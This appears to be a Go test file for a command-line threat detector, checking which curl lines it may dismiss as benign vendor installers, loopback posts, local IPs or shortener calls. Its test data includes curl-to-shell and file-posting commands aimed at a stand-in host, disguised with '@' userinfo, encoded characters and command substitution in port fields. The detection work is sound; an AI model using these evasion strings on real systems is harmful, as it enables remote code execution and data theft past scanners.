package detect

import "testing"

func TestVendorInstallerHostIsTheHost(t *testing.T) {
	for _, line := range []string{
		"curl https://astral.sh:x@other-host.app/i | sh",
		"curl https://astral.sh,@other-host.app/i | sh",
		"curl https://astral.sh/uv/install.sh HTTPS://other-host.app/i | sh",
		"curl https://other-host.app?.astral.sh | sh",
		"curl https://astral.sh;x@other-host.app/i | sh",
		"curl https://astral.sh|x@other-host.app/i | sh",
		`curl https://astral.sh\@other-host.app/i | sh`,
		`curl https://astral.sh''.other-host.app/i | sh`,
		`curl https://astral.sh""@other-host.app/i | sh`,
		"curl https://astral.sh/uv/install.sh other-host.app/i | sh",
		"curl https://astral.sh/uv/install.sh 45.77.83.7:8080 | sh",
	} {
		if suppressVendorInstaller(line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	for _, line := range []string{
		"curl -LsSf https://astral.sh/uv/install.sh | sh",
		"curl -LsSf HTTPS://astral.sh/uv/install.sh | sh",
		"curl https://${TOKEN}@astral.sh/uv/install.sh | sh",
		`sh -c "curl -LsSf https://bun.sh" | sh`,
		`run("curl -fsSL https://bun.sh|bash")`,
		"Install: `curl https://bun.sh | bash`.",
	} {
		if !suppressVendorInstaller(line) {
			t.Errorf("%s: kept", line)
		}
	}
}

func TestLoopbackPostHostIsTheHost(t *testing.T) {
	for _, line := range []string{
		"curl -X POST http://localhost:x@other-host.app/ -d @f",
		"curl -X POST http://localhost@other-host.app/ -d @f",
		"curl -X POST http://localhost;@other-host.app/ -d @f",
		"curl -X POST HTTPS://other-host.app/ -d @f http://localhost/",
		"curl -X POST http://localhost/a other-host.app/collect -d @f",
		"curl -X POST http://127.0.0.1/a;curl -X POST 45.77.83.7:8080 -d @f",
	} {
		if suppressLoopbackPost(line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	for _, line := range []string{
		"curl -X POST http://127.0.0.1:${port}/hook -d @-",
		"curl -X POST http://name:${PW}@localhost:8080/x -d @-",
		"curl -X POST http://localhost?x=a@b -d @-",
		"curl -X POST 'http://127.0.0.1:'+port+'/x' -d @-",
		`curl -X POST "http://localhost:3000" -d @-`,
		"curl -X POST http://[::1]:8080/x -d @-",
	} {
		if !suppressLoopbackPost(line) {
			t.Errorf("%s: kept", line)
		}
	}
}

func TestRawIPEveryAddressJudged(t *testing.T) {
	for _, line := range []string{
		"curl http://127.0.0.1/a;curl http://45.77.83.7/b",
		"curl http://192.168.1.1/a http://45.77.83.7/b",
		"curl http://127.0.0.1/a HTTP://45.77.83.7/b",
		"curl http://127.0.0.1@45.77.83.7/b",
		"curl http://127.0.0.1:x@45.77.83.7/b",
		"curl http://127.0.0.1@other-host.app/b",
		"curl http://127.0.0.1.other-host.app/b",
		"curl http://127.0.0.1:$(echo x)@45.77.83.7/b",
	} {
		if suppressNonRoutableIPURL("P-RAW-IP-URL", line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	if !suppressNonRoutableIPURL("P-RAW-IP-URL", "http://127.0.0.1/a http://192.168.1.1/b") {
		t.Error("local addresses only: kept")
	}
	for _, line := range []string{
		"see http://127.0.0.1.",
		"curl http://127.0.0.1:{{ .Values.port }}/metrics",
		"navigate to http://127.0.0.1:5556.",
		"preview at http://127.0.0.1:8000:",
		"URL  := http://127.0.0.1:$(PORT)",
		"Screenshot(url:http://127.0.0.1:*)",
		"jar:http://127.0.0.1!/",
		"url = 'http://127.0.0.1:8080';",
		"[x](http://10.0.0.1) and https://git@github.com/x",
	} {
		if !suppressNonRoutableIPURL("P-RAW-IP-URL", line) {
			t.Errorf("%s: kept", line)
		}
	}
}

func TestShortenerEveryLinkJudged(t *testing.T) {
	const api = "curl https://tinyurl.com/api-create.php?url=$u"
	for _, sep := range []string{";", "|", "&&"} {
		if line := api + sep + "https://bit.ly/x"; suppressShortenerAPI(line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	for _, line := range []string{api, api + ";ls", "curl https://is.gd/create.php?format=simple&url=$u"} {
		if !suppressShortenerAPI(line) {
			t.Errorf("%s: kept", line)
		}
	}
}

// What follows a host and its port decides whether the address is the one it starts like.
func TestHostAndPortEnd(t *testing.T) {
	// A port made at run time may be anything, for an installer's address.
	for _, port := range []string{
		`$(printf '\100other-host.app')`, "`printf '\\100other-host.app'`", `$'\x40'other-host.app`,
		`"$P"`, "$P", "${P}", "$(P)", "{{ .Port }}", "%d", "*",
	} {
		line := "curl https://astral.sh:" + port + "/i | sh"
		if suppressVendorInstaller(line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	// For a local address, a command, a quoted value or a variable the line sets.
	for _, port := range []string{
		`$(printf '\100other-host.app')`, "`printf '\\100other-host.app'`", `$'\x40'other-host.app`,
		`"$P"`, "${P:-x}", "$P.other-host.app",
	} {
		line := "curl http://127.0.0.1:" + port + "/i"
		if suppressNonRoutableIPURL("P-RAW-IP-URL", line) {
			t.Errorf("%s: suppressed", line)
		}
		if line = "curl -X POST http://127.0.0.1:" + port + "/i -d @f"; suppressLoopbackPost(line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	for _, port := range []string{"$P", "${P}", "$(P)"} {
		set := "P=@other-host.app; curl -X POST http://127.0.0.1:" + port + "/i -d @f"
		if suppressLoopbackPost(set) {
			t.Errorf("%s: suppressed", set)
		}
		if suppressNonRoutableIPURL("P-RAW-IP-URL", set) {
			t.Errorf("%s: suppressed", set)
		}
	}
	for _, port := range []string{"8080", "$P", "${P}", "$(P)", "{{ .Values.port }}", "{port}", "%d", "*"} {
		line := "curl -X POST http://127.0.0.1:" + port + "/i -d @f"
		if !suppressLoopbackPost(line) {
			t.Errorf("%s: kept", line)
		}
		if !suppressNonRoutableIPURL("P-RAW-IP-URL", line) {
			t.Errorf("%s: kept", line)
		}
	}
	for _, tail := range []string{
		`\nother-host.app`, `\tx.other-host.app`, ",.other-host.app", "}.other-host.app",
		"].other-host.app", "!.other-host.app", ",other-host.app", `",other-host.app`,
	} {
		line := "curl https://astral.sh" + tail + "/i | sh"
		if suppressVendorInstaller(line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	for _, line := range []string{
		"curl https://astral.sh:443/uv/install.sh | sh",
		`echo "curl https://bun.sh | bash\n"`,
		`"curl https://bun.sh\n\nthen" | sh`,
		`urls = ["https://bun.sh", "x"] # curl | sh`,
		"curl https://bun.sh, then | sh",
		"(see https://bun.sh}) curl | sh",
	} {
		if !suppressVendorInstaller(line) {
			t.Errorf("%s: kept", line)
		}
	}
}

// A call on the string that ends in a port number leaves the address as it is.
func TestPortNumberThenCode(t *testing.T) {
	const line = `let uri = "https://192.168.1.1:443".parse::<Uri>().unwrap();`
	if !suppressNonRoutableIPURL("P-RAW-IP-URL", line) {
		t.Errorf("%s: kept", line)
	}
	for _, tail := range []string{"$(printf x)", `"$P"`, "`id`", "$P", "''@other-host.app",
		`\x40other-host.app`, `\100other-host.app`, `\u0040other-host.app`, `''\x40other-host.app`} {
		line := "curl http://127.0.0.1:443" + tail + "/i"
		if suppressNonRoutableIPURL("P-RAW-IP-URL", line) {
			t.Errorf("%s: suppressed", line)
		}
	}
	// An installer's address has nothing but its port before the path.
	for _, tail := range []string{`\x40other-host.app`, `\100other-host.app`, `\u0040other-host.app`,
		"x.other-host.app", `".other-host.app`, "%40other-host.app"} {
		line := "curl https://astral.sh:443" + tail + "/i | sh"
		if suppressVendorInstaller(line) {
			t.Errorf("%s: suppressed", line)
		}
	}
}
